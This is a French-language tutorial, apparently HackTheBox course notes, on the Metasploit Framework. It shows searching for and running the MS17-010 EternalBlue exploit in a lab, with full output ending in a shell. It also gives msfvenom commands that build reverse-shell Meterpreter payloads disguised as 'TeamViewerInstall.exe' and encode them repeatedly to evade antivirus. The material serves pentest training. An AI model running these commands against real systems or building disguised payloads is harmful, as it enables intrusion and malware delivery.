---
icon: rocket
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Metasploit

## Metasploit:

{% hint style="info" %}
Metasploit est une plateforme de test de pénétration (pentesting) open source largement utilisée par les professionnels de la sécurité informatique pour évaluer la vulnérabilité des systèmes informatiques. Il fournit un ensemble d'outils et de ressources permettant de découvrir, d'exploiter et de sécuriser les failles de sécurité dans les réseaux, les systèmes d'exploitation, les applications et d'autres composants informatiques. En résumé, Metasploit est un cadre complet pour effectuer des tests d'intrusion et des audits de sécurité.
{% endhint %}

Par défaut, tous les fichiers de base liés à Metasploit Framework peuvent être trouvés `/usr/share/metasploit-framework`

### **Modules:**

Les modules détaillés ci-dessus sont répartis en catégories distinctes dans ce dossier. Nous les détaillerons dans les sections suivantes. Ils sont contenus dans les dossiers suivante:<br>

<figure><img src="../../.gitbook/assets/image (2425).png" alt=""><figcaption></figcaption></figure>

### **Plugins:**

Les plugins offrent au pentester plus de flexibilité lors de leur utilisation `msfconsole`puisqu'ils peuvent facilement être chargés manuellement ou automatiquement selon les besoins pour fournir des fonctionnalités et une automatisation supplémentaires lors de notre évaluation.

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2426).png" alt=""><figcaption></figcaption></figure></div>

### Scénarios:

Fonctionnalité Meterpreter et autres scripts utiles.

<figure><img src="../../.gitbook/assets/image (2427).png" alt="" width="471"><figcaption></figcaption></figure>

### **Outils:**

Utilitaires de ligne de commande pouvant être appelés directement depuis le `msfconsole`menu

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2428).png" alt=""><figcaption></figcaption></figure></div>

## MSFconsole

<figure><img src="../../.gitbook/assets/image (2424).png" alt=""><figcaption></figcaption></figure>

### Structure d'engagement de MSF

La structure d’engagement du MSF peut être divisée en cinq catégories principales.

* Énumération
* Préparation
* Exploitation
* Élévation des privilèges
* Post-Exploitation

{% hint style="info" %}
Cette division nous permet de trouver et de sélectionner plus facilement les fonctionnalités MSF appropriées de manière plus structurée et de travailler avec elles en conséquence. Chacune de ces catégories comprend différentes sous-catégories destinées à des fins spécifiques. Il s'agit par exemple de la validation des services et de la recherche sur les vulnérabilités.
{% endhint %}

<figure><img src="../../.gitbook/assets/image (2423).png" alt=""><figcaption></figcaption></figure>

## **Components**

### Recherche de modules:

#### Une fois que nous sommes dans le `msfconsole`, nous pouvons sélectionner parmi une longue liste contenant tous les modules Metasploit disponibles. Chacun d'entre eux est structuré en dossiers, qui ressembleront à ceci :

**Syntaxe:**

```bash
<No.> <type>/<os>/<service>/<name>
```

**Exemple**

```bash
794 exploit/windows/ftp/scriptftp_list
```

1. **NO:**

Le `No.`tag sera affiché pour sélectionner l'exploit que nous souhaitons par la suite lors de nos recherches. Nous verrons `No.`plus tard à quel point le tag peut être utile pour sélectionner des modules Metasploit spécifiques.

2. **Type:**

| Type:       | **Description**                                                                                                                        |
| ----------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| `Auxiliary` | Fonctionnalités d'analyse, de fuzzing, de détection et d'administration. Offrez une assistance et des fonctionnalités supplémentaires. |
| `Encoders`  | Assurez-vous que les charges utiles sont intactes jusqu'à leur destination.                                                            |
| `Exploits`  | Définis comme des modules qui exploitent une vulnérabilité qui permettra la livraison de la charge utile.                              |
| `NOPs`      | (Aucun code d'opération) Gardez les tailles de charge utile cohérentes entre les tentatives d'exploitation.                            |
| `Payloads`  | Le code s'exécute à distance et rappelle la machine de l'attaquant pour établir une connexion (ou un shell).                           |
| `Plugins`   | Des scripts supplémentaires peuvent être intégrés dans une évaluation `msfconsole`et coexister.                                        |
| `Post`      | Large gamme de modules pour collecter des informations, approfondir, etc.                                                              |

3.  **OS:**

    La `OS`balise spécifie le système d'exploitation et l'architecture pour lesquels le module a été créé. Naturellement, différents systèmes d'exploitation nécessitent l'exécution de codes différents pour obtenir les résultats souhaités
4.  **Service:**

    La `Service`balise fait référence au service vulnérable qui s'exécute sur la machine cible. Pour certains modules, tels que ceux `auxiliary`de ou `post`, cette balise peut faire référence à une activité plus générale comme `gather`, faisant référence à la collecte d'informations d'identification, par exemple.
5.  **Name:**

    Enfin, la `Name`balise explique l’action réelle qui peut être effectuée à l’aide de ce module créé dans un but précis.

**MSF - Fonction de recherche**

Par exemple, nous pouvons essayer de trouver l' `EternalRomance`exploit pour les anciens systèmes d'exploitation Windows. Cela pourrait ressembler à ceci :

`search eternalromance`

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2430).png" alt=""><figcaption></figcaption></figure></div>

### **Recherche spécifique:**

Nous pouvons également rendre notre recherche un peu plus grossière et la réduire à une seule catégorie de services. Par exemple, pour le CVE, nous pourrions spécifier l'année ( `cve:<year>`), la plateforme Windows ( `platform:<os>`), le type de module que nous souhaitons trouver ( `type:<auxiliary/exploit/post>`), le rang de fiabilité ( `rank:<rank>`) et le nom de la recherche ( `<pattern>`). Cela réduirait nos résultats à ceux qui correspondent à tous les éléments ci-dessus.

```bash
search type:exploit platform:windows cve:2021 rank:excellent microsoft
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2431).png" alt=""><figcaption></figcaption></figure></div>

### Utilisation des modules:

Pour sélectionner notre premier module, nous devons d'abord en trouver un. Supposons que nous ayons une cible exécutant une version de SMB vulnérable aux exploits EternalRomance (MS17/_010). Nous avons constaté que le port 445 du serveur SMB est ouvert lors de l'analyse de la cible.

**Recherche de MS17/_010**

`search ms17_010`

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (2432).png" alt=""><figcaption></figcaption></figure></div>

**MSF - Sélectionner un module**

Pour utiliser un module dans Metasploit, commencez par insérer la commande `use` suivie du numéro de module souhaité, puis utilisez la commande `options` pour afficher les détails et configurations disponibles pour ce module.

```bash
Matching Modules
================

   #  Name                                  Disclosure Date  Rank    Check  Description
   -  ----                                  ---------------  ----    -----  -----------
   0  exploit/windows/smb/ms17_010_psexec   2017-03-14       normal  Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
   1  auxiliary/admin/smb/ms17_010_command  2017-03-14       normal  No     MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Command Execution


msf6 > use 0
msf6 exploit(windows/smb/ms17_010_psexec) > options

Module options (exploit/windows/smb/ms17_010_psexec):

   Name                  Current Setting                          Required  Description
   ----                  ---------------                          --------  -----------
   DBGTRACE              false                                    yes       Show extra debug trace info
   LEAKATTEMPTS          99                                       yes       How many times to try to leak transaction
   NAMEDPIPE                                                      no        A named pipe that can be connected to (leave blank for auto)
   NAMED_PIPES           /usr/share/metasploit-framework/data/wo  yes       List of named pipes to check
                         rdlists/named_pipes.txt
   RHOSTS                                                         yes       The target host(s), see https://github.com/rapid7/metasploit-framework
                                                                            /wiki/Using-Metasploit
   RPORT                 445                                      yes       The Target port (TCP)
   SERVICE_DESCRIPTION                                            no        Service description to to be used on target for pretty listing
   SERVICE_DISPLAY_NAME                                           no        The service display name
   SERVICE_NAME                                                   no        The service name
   SHARE                 ADMIN$                                   yes       The share to connect to, can be an admin share (ADMIN$,C$,...) or a no
                                                                            rmal read/write folder share
   SMBDomain             .                                        no        The Windows domain to use for authentication
   SMBPass                                                        no        The password for the specified username
   SMBUser                                                        no        The username to authenticate as


Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST                      yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic
```

**Informations sur le module**

Nous pouvons utiliser la commande `info`après avoir sélectionné le module si nous voulons en savoir plus sur le module. Cela nous donnera une série d'informations qui peuvent être importantes pour nous.

```bash
msf6 exploit(windows/smb/ms17_010_psexec) > info

       Name: MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
     Module: exploit/windows/smb/ms17_010_psexec
   Platform: Windows
       Arch: x86, x64
 Privileged: No
    License: Metasploit Framework License (BSD)
       Rank: Normal
  Disclosed: 2017-03-14

Provided by:
  sleepya
  zerosum0x0
  Shadow Brokers
  Equation Group

Available targets:
  Id  Name
  --  ----
  0   Automatic
  1   PowerShell
  2   Native upload
  3   MOF upload

Check supported:
  Yes

Basic options:
  Name                  Current Setting                          Required  Description
  ----                  ---------------                          --------  -----------
  DBGTRACE              false                                    yes       Show extra debug trace info
  LEAKATTEMPTS          99                                       yes       How many times to try to leak transaction
  NAMEDPIPE                                                      no        A named pipe that can be connected to (leave blank for auto)
  NAMED_PIPES           /usr/share/metasploit-framework/data/wo  yes       List of named pipes to check
                        rdlists/named_pipes.txt
  RHOSTS                                                         yes       The target host(s), see https://github.com/rapid7/metasploit-framework/
                                                                           wiki/Using-Metasploit
  RPORT                 445                                      yes       The Target port (TCP)
  SERVICE_DESCRIPTION                                            no        Service description to to be used on target for pretty listing
  SERVICE_DISPLAY_NAME                                           no        The service display name
  SERVICE_NAME                                                   no        The service name
  SHARE                 ADMIN$                                   yes       The share to connect to, can be an admin share (ADMIN$,C$,...) or a nor
                                                                           mal read/write folder share
  SMBDomain             .                                        no        The Windows domain to use for authentication
  SMBPass                                                        no        The password for the specified username
  SMBUser                                                        no        The username to authenticate as

Payload information:
  Space: 3072

Description:
  This module will exploit SMB with vulnerabilities in MS17-010 to
  achieve a write-what-where primitive. This will then be used to
  overwrite the connection session information with as an
  Administrator session. From there, the normal psexec payload code
  execution is done. Exploits a type confusion between Transaction and
  WriteAndX requests and a race condition in Transaction requests, as
  seen in the EternalRomance, EternalChampion, and EternalSynergy
  exploits. This exploit chain is more reliable than the EternalBlue
  exploit, but requires a named pipe.

References:
  https://docs.microsoft.com/en-us/security-updates/SecurityBulletins/2017/MS17-010
  https://nvd.nist.gov/vuln/detail/CVE-2017-0143
  https://nvd.nist.gov/vuln/detail/CVE-2017-0146
  https://nvd.nist.gov/vuln/detail/CVE-2017-0147
  https://github.com/worawit/MS17-010
  https://hitcon.org/2017/CMT/slide-files/d2_s2_r0.pdf
  https://blogs.technet.microsoft.com/srd/2017/06/29/eternal-champion-exploit-analysis/

Also known as:
  ETERNALSYNERGY
  ETERNALROMANCE
  ETERNALCHAMPION
  ETERNALBLUE
```

**Spécification de la cible**

Une fois que nous sommes convaincus que le module sélectionné est le bon pour notre objectif, nous devons définir certaines spécifications pour personnaliser le module afin de l'utiliser avec succès sur notre hôte cible, comme la définition de la cible ( `RHOST`ou `RHOSTS`).

```bash
set RHOSTS 10.10.10.100
```

De plus, il existe l'option `setg`, qui spécifie les options sélectionnées par nous comme permanentes jusqu'au redémarrage du programme.

<figure><img src="../../.gitbook/assets/image (2434).png" alt=""><figcaption></figcaption></figure>

**Exécution d'exploits**

Une fois que tout est configuré et prêt à être lancé, nous pouvons procéder au lancement de l'attaque. Commande : `run`

```powerquery
msf6 exploit(windows/smb/ms17_010_psexec) > run

[*] Started reverse TCP handler on 10.10.14.15:4444
[*] 10.10.10.40:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.10.10.40:445       - Host is likely VULNERABLE to MS17-010! - Windows 7 Professional 7601 Service Pack 1 x64 (64-bit)
[*] 10.10.10.40:445       - Scanned 1 of 1 hosts (100% complete)
[*] 10.10.10.40:445 - Connecting to target for exploitation.
[+] 10.10.10.40:445 - Connection established for exploitation.
[+] 10.10.10.40:445 - Target OS selected valid for OS indicated by SMB reply
[*] 10.10.10.40:445 - CORE raw buffer dump (42 bytes)
[*] 10.10.10.40:445 - 0x00000000  57 69 6e 64 6f 77 73 20 37 20 50 72 6f 66 65 73  Windows 7 Profes
[*] 10.10.10.40:445 - 0x00000010  73 69 6f 6e 61 6c 20 37 36 30 31 20 53 65 72 76  sional 7601 Serv
[*] 10.10.10.40:445 - 0x00000020  69 63 65 20 50 61 63 6b 20 31                    ice Pack 1
[+] 10.10.10.40:445 - Target arch selected valid for arch indicated by DCE/RPC reply
[*] 10.10.10.40:445 - Trying exploit with 12 Groom Allocations.
[*] 10.10.10.40:445 - Sending all but last fragment of exploit packet
[*] 10.10.10.40:445 - Starting non-paged pool grooming
[+] 10.10.10.40:445 - Sending SMBv2 buffers
[+] 10.10.10.40:445 - Closing SMBv1 connection creating free hole adjacent to SMBv2 buffer.
[*] 10.10.10.40:445 - Sending final SMBv2 buffers.
[*] 10.10.10.40:445 - Sending last fragment of exploit packet!
[*] 10.10.10.40:445 - Receiving response from exploit packet
[+] 10.10.10.40:445 - ETERNALBLUE overwrite completed successfully (0xC000000D)!
[*] 10.10.10.40:445 - Sending egg to corrupted connection.
[*] 10.10.10.40:445 - Triggering free of corrupted buffer.
[*] Command shell session 1 opened (10.10.14.15:4444 -> 10.10.10.40:49158) at 2020-08-13 21:37:21 +0000
[+] 10.10.10.40:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.10.10.40:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-WIN-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=
[+] 10.10.10.40:445 - =-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=-=


meterpreter> shell

C:/Windows/system32>
```

## Targets

### **Show Targets:**

La `show targets`commande émise dans une vue de module d'exploitation affichera toutes les cibles vulnérables disponibles pour cet exploit spécifique. Si vous laissez la sélection sur , `Automatic`msfconsole saura qu'il doit effectuer une détection de service sur la cible donnée avant de lancer une attaque réussie.

<figure><img src="../../.gitbook/assets/image (2435).png" alt=""><figcaption></figcaption></figure>

Cependant, si nous savons quelles versions s’exécutent sur notre cible, nous pouvons utiliser la `set target <index no.>`commande pour choisir une cible dans la liste.

```shell-session
msf6 exploit(windows/browser/ie_execcommand_uaf) > set target 6

target => 6
```

### Payloads:

{% hint style="info" %}
Dans `Payload` Metasploit, un module aide le module d'exploitation à renvoyer (généralement) un `shell` à l'attaquant. Les charges utiles sont envoyées avec l'exploit lui-même pour contourner les procédures de fonctionnement standard du service vulnérable ( exploits job), puis s'exécutent sur le système d'exploitation cible pour renvoyer généralement une connexion inverse à l'attaquant et établir une prise de position ( payload's job).
{% endhint %}

Il existe trois types différents de modules de charge utile dans le framework Metasploit : Singles, Stagers et Stages.

1. **Payloads Single** :

> Une payload simple contient tout le code nécessaire pour l'exploit et l'exécution dans une seule charge utile autonome. Cela les rend plus stables, car il n'y a qu'un seul élément à exécuter. Cependant, elles peuvent être limitées par leur taille, car certaines attaques ne supportent pas de payloads trop volumineux. Elles sont idéales pour des actions immédiates, comme ajouter un utilisateur ou démarrer un processus sur la cible.

2. **Payloads Stagers:**

> Les payloads de type stageur fonctionnent avec des charges utiles de type "Stage" en divisant la charge en plusieurs étapes. Un stageur réside sur le système de l'attaquant et initie la connexion réseau avec la cible lorsque l’étape est exécutée sur la machine distante. Ils sont conçus pour être petits et fiables, facilitant ainsi l’établissement de connexions. Les stageurs Windows sont également disponibles en versions "NX" (pour la compatibilité avec la protection DEP) et "NO-NX", avec NX étant plus volumineux mais adapté aux systèmes modernes.

3. **Payloads Stages**:

> Les payloads d’étapes sont des composants téléchargés par les stageurs pour des fonctionnalités avancées et sans limitation de taille. Ils sont utilisés pour des charges complexes comme Meterpreter ou l’injection VNC. Pour minimiser les erreurs, les stages utilisent des stageurs intermédiaires pour garantir la stabilité du téléchargement. Ils sont particulièrement adaptés aux attaques multi-étapes nécessitant un flux de données fiable et soutenu.

### Staged Payloads:

**Charges utiles par étapes**

En tant qu'utilisateur de Metasploit, nous les rencontrerons sous les noms communs `reverse_tcp`, `reverse_https`, et `bind_tcp`. Par exemple, sous la `show payloads`commande , vous pouvez rechercher les charges utiles qui ressemblent à ce qui suit :

<figure><img src="../../.gitbook/assets/image (2436).png" alt=""><figcaption></figcaption></figure>

### **Payloads Meterpreter:**

`Meterpreter` est une charge utile avancée utilisant l'injection DLL pour établir une connexion stable et persistante, entièrement en mémoire, rendant sa détection difficile. Elle permet de charger dynamiquement des scripts et plugins. Une fois lancée, elle ouvre une session offrant des commandes spécifiques pour contrôler le système cible : `capture de frappes, récupération de mots de passe, écoute du microphone, etc.`

### Searching for Payloads:

Pour sélectionner notre première charge utile, nous devons savoir ce que nous voulons faire sur la machine cible. Par exemple, si nous optons pour la persistance des accès, nous souhaiterons probablement sélectionner une charge utile Meterpreter.

En parcourant la liste ci-dessus, nous trouvons la section contenant `Meterpreter Payloads for Windows(x64)`.

<pre class="language-bash"><code class="lang-bash">   515  windows/x64/meterpreter/bind_ipv6_tcp                                manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 IPv6 Bind TCP Stager
<strong>   516  windows/x64/meterpreter/bind_ipv6_tcp_uuid                           manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 IPv6 Bind TCP Stager with UUID Support
</strong>   517  windows/x64/meterpreter/bind_named_pipe                              manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Bind Named Pipe Stager
   518  windows/x64/meterpreter/bind_tcp                                     manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Bind TCP Stager
   519  windows/x64/meterpreter/bind_tcp_rc4                                 manual  No     Windows Meterpreter (Reflective Injection x64), Bind TCP Stager (RC4 Stage Encryption, Metasm)
   520  windows/x64/meterpreter/bind_tcp_uuid                                manual  No     Windows Meterpreter (Reflective Injection x64), Bind TCP Stager with UUID Support (Windows x64)
   521  windows/x64/meterpreter/reverse_http                                 manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse HTTP Stager (wininet)
   522  windows/x64/meterpreter/reverse_https                                manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse HTTP Stager (wininet)
   523  windows/x64/meterpreter/reverse_named_pipe                           manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse Named Pipe (SMB) Stager
   524  windows/x64/meterpreter/reverse_tcp                                  manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse TCP Stager
   525  windows/x64/meterpreter/reverse_tcp_rc4                              manual  No     Windows Meterpreter (Reflective Injection x64), Reverse TCP Stager (RC4 Stage Encryption, Metasm)
   526  windows/x64/meterpreter/reverse_tcp_uuid                             manual  No     Windows Meterpreter (Reflective Injection x64), Reverse TCP Stager with UUID Support (Windows x64)
   527  windows/x64/meterpreter/reverse_winhttp                              manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse HTTP Stager (winhttp)
   528  windows/x64/meterpreter/reverse_winhttps                             manual  No     Windows Meterpreter (Reflective Injection x64), Windows x64 Reverse HTTPS Stager (winhttp)
   529  windows/x64/meterpreter_bind_named_pipe                              manual  No     Windows Meterpreter Shell, Bind Named Pipe Inline (x64)
   530  windows/x64/meterpreter_bind_tcp                                     manual  No     Windows Meterpreter Shell, Bind TCP Inline (x64)
   531  windows/x64/meterpreter_reverse_http                                 manual  No     Windows Meterpreter Shell, Reverse HTTP Inline (x64)
   532  windows/x64/meterpreter_reverse_https                                manual  No     Windows Meterpreter Shell, Reverse HTTPS Inline (x64)
   533  windows/x64/meterpreter_reverse_ipv6_tcp                             manual  No     Windows Meterpreter Shell, Reverse TCP Inline (IPv6) (x64)
   534  windows/x64/meterpreter_reverse_tcp                                  manual  No     Windows Meterpreter Shell, Reverse TCP Inline x64
</code></pre>

### **Searching for Specific Payload:**

On pouvons également utiliser `grep`in pour filtrer des termes spécifiques. Cela accélérerait la recherche et, par conséquent, notre sélection.

```bash
grep meterpreter show payloads
```

<figure><img src="../../.gitbook/assets/image (2437).png" alt=""><figcaption></figcaption></figure>

Nous pouvons maintenant ajouter une autre `grep`commande après la première et rechercher `reverse_tcp`.

```bash
grep meterpreter grep reverse_tcp show payloads
```

<figure><img src="../../.gitbook/assets/image (2438).png" alt=""><figcaption></figcaption></figure>

### **Select Payload:**

Nous l'utilisons `set payload <no.>`uniquement après avoir sélectionné un module Exploit pour commencer.

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) > set payload 15

payload => windows/x64/meterpreter/reverse_tcp
```

### Using Payloads:

Pour la partie Exploit, nous devrons définir les éléments suivants :

| **Paramètre** | **Description**                                   |
| ------------- | ------------------------------------------------- |
| `RHOSTS`      | L'adresse IP de l'hôte distant, la machine cible. |
| `RPORT`       | Le Port de l'hôte distant.                        |

Pour la partie charge utile, nous devrons définir les éléments suivants :

| **Paramètre** | **Description**                                                                             |
| ------------- | ------------------------------------------------------------------------------------------- |
| `LHOST`       | L'adresse IP de l'hôte, la machine de l'attaquant.                                          |
| `LPORT`       | Ne nécessite pas de modification, il suffit de vérifier que le port n'est pas déjà utilisé. |

### Payload Types:

| **Charge utile**                  | **Description**                                                                                             |
| --------------------------------- | ----------------------------------------------------------------------------------------------------------- |
| `generic/custom`                  | Auditeur générique, multi-usage                                                                             |
| `generic/shell_bind_tcp`          | Écouteur générique, multi-usage, shell normal, liaison de connexion TCP                                     |
| `generic/shell_reverse_tcp`       | Écouteur générique, multi-usage, shell normal, connexion TCP inversée                                       |
| `windows/x64/exec`                | Exécute une commande arbitraire (Windows x64)                                                               |
| `windows/x64/loadlibrary`         | Charge un chemin de bibliothèque x64 arbitraire                                                             |
| `windows/x64/messagebox`          | Génère une boîte de dialogue via MessageBox à l'aide d'un titre, d'un texte et d'une icône personnalisables |
| `windows/x64/shell_reverse_tcp`   | Shell normal, charge utile unique, connexion TCP inversée                                                   |
| `windows/x64/shell/reverse_tcp`   | Shell normal, stager + stage, connexion TCP inversée                                                        |
| `windows/x64/shell/bind_ipv6_tcp` | Shell normal, stager + stage, liaison IPv6 TCP stager                                                       |
| `windows/x64/meterpreter/$`       | Charge utile Meterpreter + variétés ci-dessus                                                               |
| `windows/x64/powershell/$`        | Sessions PowerShell interactives + variétés ci-dessus                                                       |
| `windows/x64/vncinject/$`         | Serveur VNC (injection réflective) + variétés ci-dessus                                                     |

## Encoders

{% hint style="info" %}
Au cours des 15 années d'existence du framework Metasploit, `Encoders`nous avons contribué à rendre les charges utiles compatibles avec différentes architectures de processeurs tout en contribuant à l'évasion antivirus. `Encoders`entrent en jeu avec le rôle de modifier la charge utile pour qu'elle s'exécute sur différents systèmes d'exploitation et architectures. Ces architectures incluent :
{% endhint %}

| `x64` | `x86` | `sparc` | `ppc` | `mips` |
| ----- | ----- | ------- | ----- | ------ |

### Selecting an Encoder:

> Si nous voulions créer notre charge utile personnalisée, nous pourrions le faire via `msfpayload`, mais nous devrions l'encoder en fonction de l'architecture du système d'exploitation cible en utilisant `msfencode`afterward. Un canal prendrait la sortie d'une commande et l'enverrait à la suivante, ce qui générerait une charge utile encodée, prête à être envoyée et exécutée sur la machine cible.

{% code overflow="wrap" %}
```sh
msfvenom -p windows/shell_reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b '/x00' -f perl -e x86/shikata_ga_nai
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{D3279ABA-2960-43A3-86BE-4ECBA9376109}.png" alt=""><figcaption></figcaption></figure>

### **Generating Payload - Without Encoding:**

{% code overflow="wrap" %}
```bash
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "/x00" -f perl
```
{% endcode %}

Nous devrions maintenant regarder la première ligne du `$buf`et voir comment elle change lors de l'application d'un encodeur comme `shikata_ga_nai`.

<figure><img src="../../.gitbook/assets/{8E9B03CA-46C2-4B43-AA36-FC9B9CCC7281}.png" alt=""><figcaption></figcaption></figure>

### **Generating Payload - With Encoding:**

```bash
msfvenom -a x86 --platform windows -p windows/shell/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -b "/x00" -f perl -e x86/shikata_ga_nai
```

<figure><img src="../../.gitbook/assets/{6963439A-3BE4-4CA9-AFBF-9F1D68EF5AE4}.png" alt=""><figcaption></figcaption></figure>

### **Shikata Ga Nai Encoding:**

> Prenons l'exemple ci-dessus tel quel, un exemple hypothétique. Si nous devions encoder une charge utile exécutable une seule fois avec SGN, elle serait très probablement détectée par la plupart des antivirus actuels. Examinons cela un instant. En prenant `msfvenom`, l'indice du Framework qui traite de la génération de charge utile et des schémas d'encodage, nous avons l'entrée suivante :

{% code overflow="wrap" %}
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=8080 -e x86/shikata_ga_nai -f exe -o ./TeamViewerInstall.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{9D2F800E-06E5-46F0-B550-1CAB0EE070BB}.png" alt="" width="563"><figcaption></figcaption></figure>

Cela va générer une charge utile au `exe`format TeamViewerInstall.exe, qui est censée fonctionner sur les processeurs d'architecture x86 pour la plate-forme Windows, avec une charge utile de shell reverse/_tcp Meterpreter cachée, codée une fois avec le schéma Shikata Ga Nai. Prenons le résultat et chargeons-le sur VirusTotal.

<figure><img src="../../.gitbook/assets/image (1075).png" alt=""><figcaption></figcaption></figure>

Une meilleure option serait d'essayer de l'exécuter via plusieurs itérations du même schéma de codage :

{% code overflow="wrap" %}
```bash
msfvenom -a x86 --platform windows -p windows/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=8080 -e x86/shikata_ga_nai -f exe -i 10 -o /root/Desktop/TeamViewerInstall.exe
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (1076).png" alt="" width="563"><figcaption></figcaption></figure>

Comme nous pouvons le constater, cela ne suffit toujours pas pour échapper aux antivirus. Il existe un grand nombre de produits qui détectent encore la charge utile. Alternativement, Metasploit propose un outil appelé `msf-virustotal`que nous pouvons utiliser avec une clé API pour analyser nos charges utiles. Cependant, cela nécessite une inscription gratuite sur VirusTotal.

### **VirusTotal:**

```shell-session
jord4n@htb[/htb]$ msf-virustotal -k <API key> -f TeamViewerInstall.exe

[*] Using API key: <API key>
[*] Please wait while I upload TeamViewerInstall.exe...
[*] VirusTotal: Scan request successfully queued, come back later for the report
[*] Sample MD5 hash    : 4f54cc46e2f55be168cc6114b74a3130
[*] Sample SHA1 hash   : 53fcb4ed92cf40247782de41877b178ef2a9c5a9
[*] Sample SHA256 hash : 66894cbecf2d9a31220ef811a2ba65c06fdfecddbc729d006fdab10e43368da8
[*] Analysis link: https://www.virustotal.com/gui/file/<SNIP>/detection/f-<SNIP>-1651750343
[*] Requesting the report...
[*] Received code -2. Waiting for another 60 seconds...
[*] Received code -2. Waiting for another 60 seconds...
[*] Received code -2. Waiting for another 60 seconds...
[*] Received code -2. Waiting for another 60 seconds...
[*] Received code -2. Waiting for another 60 seconds...
[*] Received code -2. Waiting for another 60 seconds...
[*] Analysis Report: TeamViewerInstall.exe (51 / 68): 66894cbecf2d9a31220ef811a2ba65c06fdfecddbc729d006fdab10e43368da8
==================================================================================================================

 Antivirus             Detected  Version                                                         Result                                                     Update
 ---------             --------  -------                                                         ------                                                     ------
 ALYac                 true      1.1.3.1                                                         Trojan.CryptZ.Gen                                          20220505
 APEX                  true      6.288                                                           Malicious                                                  20220504
 AVG                   true      21.1.5827.0                                                     Win32:SwPatch [Wrm]                                        20220505
 Acronis               true      1.2.0.108                                                       suspicious                                                 20220426
 Ad-Aware              true      3.0.21.193                                                      Trojan.CryptZ.Gen                                          20220505
 AhnLab-V3             true      3.21.3.10230                                                    Trojan/Win32.Shell.R1283                                   20220505
 Alibaba               false     0.3.0.5                                                                                                                    20190527
 Antiy-AVL             false     3.0                                                                                                                        20220505
 Arcabit               true      1.0.0.889                                                       Trojan.CryptZ.Gen                                          20220505
 Avast                 true      21.1.5827.0                                                     Win32:SwPatch [Wrm]                                        20220505
 Avira                 true      8.3.3.14                                                        TR/Patched.Gen2                                            20220505
 Baidu                 false     1.0.0.2                                                                                                                    20190318
 BitDefender           true      7.2                                                             Trojan.CryptZ.Gen                                          20220505
 BitDefenderTheta      true      7.2.37796.0                                                     Gen:NN.ZexaF.34638.eq1@aC@Q!ici                            20220428
 Bkav                  true      1.3.0.9899                                                      W32.FamVT.RorenNHc.Trojan                                  20220505
 CAT-QuickHeal         true      14.00                                                           Trojan.Swrort.A                                            20220505
 CMC                   false     2.10.2019.1                                                                                                                20211026
 ClamAV                true      0.105.0.0                                                       Win.Trojan.MSShellcode-6360728-0                           20220505
 Comodo                true      34592                                                           TrojWare.Win32.Rozena.A@4jwdqr                             20220505
 CrowdStrike           true      1.0                                                             win/malicious_confidence_100% (D)                          20220418
 Cylance               true      2.3.1.101                                                       Unsafe                                                     20220505
 Cynet                 true      4.0.0.27                                                        Malicious (score: 100)                                     20220505
 Cyren                 true      6.5.1.2                                                         W32/Swrort.A.gen!Eldorado                                  20220505
 DrWeb                 true      7.0.56.4040                                                     Trojan.Swrort.1                                            20220505
 ESET-NOD32            true      25218                                                           a variant of Win32/Rozena.AA                               20220505
 Elastic               true      4.0.36                                                          malicious (high confidence)                                20220503
 Emsisoft              true      2021.5.0.7597                                                   Trojan.CryptZ.Gen (B)                                      20220505
 F-Secure              false     18.10.978-beta,1651672875v,1651675347h,1651717942c,1650632236t                                                             20220505
 FireEye               true      35.24.1.0                                                       Generic.mg.4f54cc46e2f55be1                                20220505
 Fortinet              true      6.2.142.0                                                       MalwThreat!0971IV                                          20220505
 GData                 true      A:25.32960B:27.27244                                            Trojan.CryptZ.Gen                                          20220505
 Gridinsoft            true      1.0.77.174                                                      Trojan.Win32.Swrort.zv!s2                                  20220505
 Ikarus                true      6.0.24.0                                                        Trojan.Win32.Swrort                                        20220505
 Jiangmin              false     16.0.100                                                                                                                   20220504
 K7AntiVirus           true      12.10.42191                                                     Trojan ( 001172b51 )                                       20220505
 K7GW                  true      12.10.42191                                                     Trojan ( 001172b51 )                                       20220505
